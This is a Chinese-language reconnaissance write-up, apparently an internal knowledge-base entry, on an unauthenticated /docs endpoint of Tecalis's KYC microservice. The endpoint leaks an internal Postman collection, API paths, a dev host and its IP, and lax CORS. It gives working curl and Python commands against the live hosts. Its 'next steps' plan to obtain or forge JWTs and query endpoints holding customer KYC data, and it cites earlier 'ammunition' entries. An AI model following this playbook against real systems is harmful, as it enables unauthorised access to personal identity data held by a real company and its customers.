# Tecalis ms-mdw KYC 微服务 /docs 匿名暴露内部 Postman 集合与 dev 主机

## 结论
`ms-mdw.identity.tecalis.com` 是 Lumen/PHP 微服务，未鉴权状态下 `/docs` 直接返回内部 Postman 集合
**`micro_api_kyc`**（2.1.0 collection 格式），一次性泄露 KYC 微服务的**完整接口契约**：

- `GET  {{host}}/api/status?tkn={{jwt_tkn}}` — 描述 “Retrieves info captured during kyc process”
- `GET  {{host}}/api/config?tkn={{jwt_tkn}}` — get client config
- `GET  {{host}}/api/validate_config?tkn={{jwt_tkn}}`
- `GET  {{host}}/api/is_valid_config?tkn={{jwt_tkn}}`
- `POST {{host}}/api/save?tkn={{jwt_tkn}}` — “Save data of a kyc process”
- 另有名为 **mock jwt** 的条目，描述 “Generates a jwt for development”

同一个 JSON 的 `variable` 里还泄露内部开发基址：
`host = ttps://int-b.dev.tecalis.com/api_kyc_micro/current/public/`（原文如此，字母 `h` 缺失，疑为集合本身笔误；
补全后 `https://int-b.dev.tecalis.com/api_kyc_micro/current/public/` 可解析）。

同时该端点返回宽松 CORS：`access-control-allow-origin: *` + `access-control-allow-credentials: true`。

## 价值与边界
**价值**：省掉接口发现阶段——拿到 KYC 数据面的方法/路径/鉴权参数名（全部以 `tkn={{jwt_tkn}}` 作 query 鉴权），
再叠上 “mock jwt for development” 这条线索，可直接指向「拿到/伪造 dev JWT → 打 `/api/status` 取 KYC 采集结果」的路径。
**边界**：本条只到文档面。本次**未对任何 `/api/*` 业务端点发请求**，未读取客户 KYC 数据；
dev 主机匿名 403，未进入业务面。不要把本条写成「KYC 数据泄露」。

## 前置条件
- 目标域名公网可达，无需任何凭据（本例 Google Frontend 前置，正常浏览器 UA 即通）。
- 本机挂代理时必须 `curl -sS --noproxy '*'`（Python 用 `requests.Session().trust_env=False`），
  否则代理页/挑战页会造出假 body。

## 1) 一击定性：根页面自报 Lumen 并指向 /docs
```bash
curl -sS --noproxy '*' -i https://ms-mdw.identity.tecalis.com/
```
回显（HTTP/2 200，123B，text/html）：
```html
<p>Lumen (5.5.2) (Laravel Components 5.5.*)</p>
<a href="http://ms-mdw.identity.tecalis.com/docs">Colección de postman</a>
```
判据：出现 Lumen 版本串 + 明文的 `/docs` 链接（这是产品默认首页，属于可直接枚举的入口）。

## 2) 取文档（核心）
```bash
curl -sS --noproxy '*' -D docs.hdr -o docs.json https://ms-mdw.identity.tecalis.com/docs
```
判据（四条同时满足）：
- `HTTP/2 200`，`content-length` 约 3.2KB，`content-type: text/html; charset=UTF-8`
- `x-powered-by: PHP/7.2.34`
- `access-control-allow-origin: *` 且 `access-control-allow-credentials: true`（宽松 CORS）
- body 可 `json.loads`，`info.name == "micro_api_kyc"`、`info.schema` 为 Postman collection v2.1.0，
  `item[]` 含 `/api/status|config|validate_config|is_valid_config|save` 与 mock jwt 条目

提取关键线索：
```bash
python3 - <<'PY'
import json; c=json.load(open('docs.json'))
print(c['info']['name'])
for i in c['item']:
    r=i.get('request',{})
    print(r.get('method','-'), (r.get('url') or {}).get('raw',''), '|', i.get('description','')[:60])
print([v for v in c.get('variable',[]) if v.get('key')=='host'])
PY
```

## 3) 内部 dev 主机线索（只验证存在性，不越界）
```bash
getent hosts int-b.dev.tecalis.com      # -> 35.204.209.143 lamarr.srv.tecalis.com int-b.dev.tecalis.com
curl -sS --noproxy '*' -i https://int-b.dev.tecalis.com/
```
回显：`HTTP/1.1 403 Forbidden`，`Apache/2.4.38 (Debian) Server at int-b.dev.tecalis.com Port 8080`。
判据：主机真实存在且有 Apache 后端，但根路径/`/login`/`/api-docs` 均 403 —— **只登记线索，不硬打**。

## 4) 对照组（区分「文档面泄露」与「业务面无鉴权」）
```bash
curl -sS --noproxy '*' -i 'https://ms-mdw.identity.tecalis.com/api/status'
```
预期：缺 `tkn` 时非 200 业务数据（鉴权/校验失败），说明业务面仍需 JWT；
文档泄露的价值是缩短路径，不是直接拿数据。

## 下一步
1. 打同族的 KYC 面：`ms-kyc.identity.tecalis.com` 的 `/login`、`/validation`、`/alt-customer`
   （已有弹药见 kb `tecalis-ms-kyc-alt-customer-auth-token-kyc-images-token-life`、`tecalis-ms-kyc-alt-customer-gcs-bucket-level-list-signature`）。
2. 从租户前端 / BFF 的 KYC 发起流程里取真实 `jwt_tkn`（形如 BFF `clients/tecalis/IndentityToken` 签发），
   再按本契约逐条打 `/api/status`、`/api/save`。
3. 若目标是 dev 环境，注意 mock jwt 条目可能给出自签能力——需实打实验证，不要凭条目名下结论。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `/docs` 404 或返回 Lumen 默认 404 页 | 该部署未注册文档路由；试 `/docs/`、`/api-docs`、`/swagger`，或改看根页面链接 |
| 200 但 body 不是 JSON | 代理/挑战页或 SPA 回落；加 `--noproxy '*'`、看 content-type 与字节数 |
| 403 且为 Google/Cloud 页 | 出口被拦或 UA 被拒；换正常浏览器 UA，降频 |
| 拿到集合但 `/api/*` 全 401 | 正常：契约需要 `tkn`；去租户前端/BFF 找签发路径，或找同族 ms-kyc |